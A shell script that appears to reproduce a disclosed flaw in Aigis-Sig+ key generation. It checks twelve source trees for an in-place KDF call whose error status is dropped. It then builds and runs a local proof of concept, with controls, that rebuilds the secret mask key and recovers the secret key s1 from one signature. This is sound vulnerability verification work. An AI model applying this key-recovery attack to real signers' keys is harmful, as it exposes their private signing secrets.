#!/bin/sh
# sign-01-14: msig_keygen expands its seed in place through a void kdf*
# wrapper that drops the pseudoXOF status (sign.c:39, hashkdf.c:8-45). If the
# fixed-size input copy fails, rho (published) and the mask key K (secret) are
# stack residue, sig_keygen returns 0, and every signature's mask is
# ExpandMask(K || mu, nonce), so whoever can rebuild K gets s1 from one
# signature.
#
# Checks the in-place call and the wrapper in all twelve trees. Then, for
# Aigis-Sig+ III (reference, USE_ICCS, harness flags) in fresh processes:
#   clang-21: a calibration run shows K = 0; a victim run with a fresh key and
#     layout gives s1 from its public key and one signature with K = 0;
#   gcc: a calibration run writes K as constants, words of rho plus fixed
#     deltas and one heap pointer; the victim's K is rebuilt from its own
#     published rho and a heap-start search over a window of 1,024 pages
#     around the true start (NGCC_LONG=1: the whole 2^18-page brk range).
# Controls: the same attacker against unfaulted key pairs finds nothing.
# About 15 seconds; NGCC_LONG=1 adds the full search (a few minutes) and
# calibration templates at sets I and II.
set -u
here=$(cd "$(dirname "$0")" && pwd)
cd "${NGCC_ROOT:-$here/..}" || exit 2
id=sign-01-14
bad() { echo "NOT CONFIRMED $id: $1"; exit 1; }
command -v gcc >/dev/null 2>&1 || { echo "SKIP $id: gcc unavailable"; exit 77; }
CLANG=${CLANG:-/usr/bin/clang-21}
impl=sign-01/Implementations/Implementations
n=0
for d in "$impl"/Reference_Implementation/Aigis-Sig+-* "$impl"/Optimized_Implementation/avx2/Aigis-Sig+-* \
         "$impl"/Additional_Implementation/neon/Aigis-Sig+-* "$impl"/Additional_Implementation/aarch64/Aigis-Sig+-*; do
    grep -Fq 'KDF(buf, 3 * SEEDBYTES, buf, SEEDBYTES);' "$d/sign.c" &&
        tr -d '\r' < "$d/hashkdf.c" | tr -d ' \t\n' | grep -Fq 'voidkdf256(uint8_t*out,intoutlen,uint8_t*in,intinlen){' &&
        n=$((n + 1))
done
[ "$n" = 12 ] || bad "in-place KDF or void wrapper found in $n of 12 trees"
grep -Fq 'return MEMORY_ALLOCATION_FAILED;' "$impl/Reference_Implementation/Aigis-Sig+-III/auxfunc.c" || bad "auxfunc.c differs"
echo "source: all 12 trees expand the key-generation seed in place through a void kdf wrapper that drops the pseudoXOF status"

tmp=$(mktemp -d) || exit 2
trap 'rm -rf -- "$tmp"' EXIT HUP INT TERM
S="sign.c polyvec.c packing.c poly.c reduce.c ntt.c rounding.c fips202.c hashkdf.c auxfunc.c SIG_AlgorithmInstance.c drng.c pspm.c rng.c"
F="-O2 -fPIC -std=gnu11 -w -fno-strict-aliasing -fwrapv -fno-omit-frame-pointer -D_GNU_SOURCE -Wno-error=implicit-function-declaration -Wno-error=incompatible-pointer-types -Wno-error=int-conversion -Wno-error=implicit-int"
build() {   # compiler label PARAMS dir
    # shellcheck disable=SC2086
    (cd "$impl/Reference_Implementation/Aigis-Sig+-$4" && "$1" $F -DPARAMS=$3 -DUSE_ICCS -I. -Wl,--wrap=malloc \
        -o "$tmp/$2$3" "$here/reproduce_keygen_kdf_fault.c" $S -lm) >"$tmp/cc_$2$3" 2>&1 ||
        { cat "$tmp/cc_$2$3"; bad "$2 set $3 build failed"; }
}
tpl() { printf '%s\n' "$1" | sed -n 's/.*template=\([^ ]*\) .*/\1/p'; }
have_clang=0; [ -x "$CLANG" ] && have_clang=1
build gcc gcc 3 III &
[ "$have_clang" = 1 ] && build "$CLANG" clang 3 III &
wait
ok=0
if [ "$have_clang" = 1 ]; then
    cal=$("$tmp/clang3" calib 2>/dev/null) || bad "clang calibration failed"
    echo "clang $cal"
    t=$(tpl "$cal")
    v=$("$tmp/clang3" victim "$t" 0 2>/dev/null); echo "clang $v"
    c=$("$tmp/clang3" control "$t" 0 2>/dev/null); echo "clang $c"
    case "$c" in *"s1 from one signature: no"*) ;; *) bad "clang control: the attacker recovered s1 from an unfaulted key";; esac
    case "$v" in *"found"*"s1 from one signature: RECOVERED"*)
        echo "ATTACK $id Aigis-Sig+ III (clang) CONFIRMED: faulted keygen returned 0 with K = 0; s1 from the public key and one signature"; ok=$((ok + 1));;
        *) echo "clang: K was not rebuilt in this run (the residue depends on the caller's stack)";; esac
else
    echo "SKIP $id clang part: $CLANG unavailable"
fi
cal=$("$tmp/gcc3" calib 2>/dev/null) || bad "gcc calibration failed"
echo "gcc $cal"
t=$(tpl "$cal")
win=1024; [ "${NGCC_LONG:-0}" = 1 ] && win=0
v=$("$tmp/gcc3" victim "$t" "$win" 2>/dev/null); echo "gcc $v"
c=$("$tmp/gcc3" control "$t" 512 2>/dev/null); echo "gcc $c"
case "$c" in *"s1 from one signature: no"*) ;; *) bad "gcc control: the attacker recovered s1 from an unfaulted key";; esac
case "$v" in *"found at the true heap start"*"s1 from one signature: RECOVERED"*)
    echo "ATTACK $id Aigis-Sig+ III (gcc) CONFIRMED: faulted keygen K rebuilt from the published rho and a heap-start search; s1 from one signature"; ok=$((ok + 1));;
    *) echo "gcc: K was not rebuilt in this run";; esac
if [ "${NGCC_LONG:-0}" = 1 ]; then
    for p in 1 2; do
        case $p in 1) d=I;; 2) d=II;; esac
        build gcc gcc $p $d; echo "gcc $("$tmp/gcc$p" calib 2>/dev/null)"
        [ "$have_clang" = 1 ] && { build "$CLANG" clang $p $d; echo "clang $("$tmp/clang$p" calib 2>/dev/null)"; }
    done
fi
[ "$ok" -ge 1 ] || bad "K was not rebuilt from public data in any build"
exit 0
